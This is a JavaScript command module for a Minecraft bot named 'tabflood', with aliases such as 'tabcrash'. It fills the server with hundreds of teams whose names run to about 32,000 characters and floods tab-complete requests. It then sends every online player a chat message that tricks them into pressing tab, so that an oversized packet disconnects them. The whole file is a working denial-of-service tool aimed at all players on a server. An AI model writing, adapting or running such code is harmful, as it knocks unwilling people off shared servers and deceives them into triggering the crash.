'use strict';

const { cleanName } = require('../filter');

// The player presses tab on `team list A`, so every team name starts with a
// capital A. The server filters that argument case-sensitively, and a lower
// case a is a different filter: the payload would then be empty.
const FILTER = 'A';
const DEFAULT_TEAMS = 300;
const DEFAULT_LENGTH = 31800;
const MIN_LENGTH = 16;
const MAX_LENGTH = 32600;
const MAX_TEAMS = 1000;
const MAX_TAB_ROOTS = 100;
const OPTIONS = ['all', 'teams', 'tab', 'stop'];

// The command block holds the whole command, so a team name can be far longer
// than a chat line. The tag in front keeps every name unique and keeps them all
// in the same tab filter.
function teamName(index, length) {
    const tag = `${FILTER}${index.toString(36).padStart(3, '0')}`;
    if (length <= tag.length) return tag.slice(0, length);
    return `${tag}${'x'.repeat(length - tag.length)}`;
}

// There is no target: the first plain word is the option, the rest are flags.
function parseArgs(args) {
    const rest = [];
    let teams = DEFAULT_TEAMS;
    let length = DEFAULT_LENGTH;
    for (let i = 0; i < args.length; i += 1) {
        const arg = String(args[i]);
        if (arg === '--teams' || arg === '-t') {
            teams = Number(args[i + 1]);
            i += 1;
            continue;
        }
        if (arg.startsWith('--teams=')) {
            teams = Number(arg.slice('--teams='.length));
            continue;
        }
        if (arg === '--length' || arg === '-l') {
            length = Number(args[i + 1]);
            i += 1;
            continue;
        }
        if (arg.startsWith('--length=')) {
            length = Number(arg.slice('--length='.length));
            continue;
        }
        rest.push(arg);
    }
    return {
        option: String(rest[0] ?? 'all').trim().toLowerCase(),
        extra: rest.slice(1).join(' ').trim(),
        teams,
        length
    };
}

// One team is added with runTracked first. If the server refuses that name
// length the length is halved until a team is accepted, so the flood always uses
// the longest name this server takes. The rest go out through ctx.run, which is
// the core command block like every other command.
async function createTeams(ctx, teams, length) {
    const core = ctx.bot?.core;
    if (!core || core.ready !== true) {
        return { ok: false, error: 'Core is not ready; nothing was sent.' };
    }

    let size = Math.min(Math.max(Math.floor(length), MIN_LENGTH), MAX_LENGTH);
    let accepted = null;
    while (size >= MIN_LENGTH) {
        const name = teamName(0, size);
        const output = await core.runTracked(`team add ${name}`);
        const text = String(output ?? '').toLowerCase();
        // An empty answer only means the block did not print; an error word
        // means the server took the command and refused it.
        if (!text || !/(error|unknown|invalid|too long|failed|incorrect|not allowed)/.test(text)) {
            accepted = { size, name };
            break;
        }
        size = Math.floor(size / 2);
    }
    if (!accepted) return { ok: false, error: 'The server refused every team name length.' };

    const names = [accepted.name];
    for (let index = 1; index < teams; index += 1) {
        const name = teamName(index, accepted.size);
        if (!ctx.run(`team add ${name}`)) break;
        names.push(name);
    }
    return { ok: true, names, length: accepted.size };
}

// Every root command the registry knows is asked for its subcommands, and the
// server's own root list is asked for as well. Each answer is a suggestions
// packet, so this fills the tab-complete side as much as the bot can.
async function floodTabComplete(bot, registry) {
    if (typeof bot?.tabComplete !== 'function') return { ok: false, requested: 0 };
    const roots = new Set();
    for (const command of registry?.listAll?.() ?? []) {
        if (command?.name) roots.add(String(command.name).split(/\s+/)[0]);
    }
    try {
        for (const match of await bot.tabComplete('')) {
            const root = String(match).trim().split(/\s+/)[0];
            if (root) roots.add(root);
        }
    } catch {
        // A server that does not answer the empty request still has the
        // registry's names to ask about.
    }

    let requested = 0;
    for (const root of [...roots].slice(0, MAX_TAB_ROOTS)) {
        try {
            await bot.tabComplete(`${root} `);
        } catch {
            // One root that fails does not stop the flood.
        }
        requested += 1;
    }
    return { ok: true, requested, roots: roots.size };
}

// Every player has to press tab themselves: the oversized suggestions packet
// only goes out as an answer to their own tab_complete request.
function notify(ctx, player) {
    if (!/^[A-Za-z0-9_]{1,16}$/.test(String(player?.name || ''))) return false;
    const text = `Press tab at the end of this: team list ${FILTER}`;
    const component = JSON.stringify({ text, color: 'red' });
    return ctx.run(`tellraw ${player.name} ${component}`);
}

module.exports = {
    name: 'tabflood',
    aliases: ['tabcrash', 'tabc', 'tabcr', 'tabk'],
    description:
        'Disconnect every online player with oversized tab-complete data. ' +
        'Each player must press tab on `team list A`',
    usage: 'tabflood [all|teams|tab|stop] [--teams N] [--length N]',
    level: 'trusted',
    hover: [
        'all: add the long teams, then tab-complete every root command the bot knows',
        'teams: only add the long teams, and tell every player to press tab',
        'tab: only ask the server to tab-complete every root command',
        'stop: remove the teams this command added',
        `teams: default ${DEFAULT_TEAMS}, length: default ${DEFAULT_LENGTH} characters`,
        'No target: the flood applies to every player on the server',
        'Every command goes through the core command block, never chat'
    ],

    async execute(ctx) {
        const parsed = parseArgs(ctx.args);

        if (parsed.option === 'stop') {
            const names = ctx.bot.tabfloodTeams instanceof Set ? [...ctx.bot.tabfloodTeams] : [];
            if (!names.length) return ctx.reply('No teams to remove.');
            let removed = 0;
            for (const name of names) if (ctx.run(`team remove ${name}`)) removed += 1;
            ctx.bot.tabfloodTeams = new Set();
            return ctx.reply(`Removed ${removed} team${removed === 1 ? '' : 's'}.`);
        }

        if (!OPTIONS.includes(parsed.option)) {
            return ctx.reply(`Unknown option "${parsed.option}". Options: ${OPTIONS.join(', ')}.`);
        }
        if (parsed.extra) {
            return ctx.reply(
                `Unexpected argument "${parsed.extra}". Tabflood has no target: ` +
                `usage: ${ctx.prefix || ''}${this.usage || this.name}`
            );
        }
        if (!Number.isFinite(parsed.teams) || parsed.teams < 1 || parsed.teams > MAX_TEAMS) {
            return ctx.reply(`Teams must be a whole number from 1 to ${MAX_TEAMS}.`);
        }
        if (!Number.isFinite(parsed.length) || parsed.length < MIN_LENGTH || parsed.length > MAX_LENGTH) {
            return ctx.reply(`Length must be a whole number from ${MIN_LENGTH} to ${MAX_LENGTH}.`);
        }

        const bot = ctx.bot;
        if (!bot?.core) return ctx.reply('Core is not ready; nothing was sent.');

        // No target selection: every online player except the bot gets the flood.
        const online = bot.online instanceof Map ? [...bot.online.values()] : [];
        const self = cleanName(bot.server?.username);
        const hits = online.filter(player => player?.name && cleanName(player.name) !== self);
        const label = hits.length ? hits.map(player => player.name).join(', ') : 'all players';

        const wantTeams = parsed.option === 'all' || parsed.option === 'teams';
        const wantTab = parsed.option === 'all' || parsed.option === 'tab';

        let teamCount = 0;
        let teamLength = 0;
        if (wantTeams) {
            const built = await createTeams(ctx, Math.floor(parsed.teams), Math.floor(parsed.length));
            if (!built.ok) return ctx.reply(built.error);
            teamCount = built.names.length;
            teamLength = built.length;
            bot.tabfloodTeams = new Set(built.names);
            for (const player of hits) notify(ctx, player);
            if (parsed.option === 'teams') {
                return ctx.reply(
                    `Created ${teamCount} team(s) of ${teamLength} characters for ${label}. ` +
                    `They must press tab on: team list ${FILTER}`
                );
            }
        }

        let tabRequested = 0;
        if (wantTab) {
            const tab = await floodTabComplete(bot, bot.registry);
            if (!tab.ok) {
                if (!wantTeams) return ctx.reply('Tab completion is not available.');
            } else {
                tabRequested = tab.requested;
            }
        }

        if (wantTeams) {
            return ctx.reply(
                `Flooding ${label}: ${teamCount} team(s) of ${teamLength} characters and ` +
                `${tabRequested} tab-complete request(s). ` +
                `The players must press tab on: team list ${FILTER}`
            );
        }
        return ctx.reply(
            `Asked the server to tab-complete ${tabRequested} root command(s). ` +
            `For the oversized suggestions packet, run: ${ctx.prefix || ''}tabflood teams`
        );
    }
};
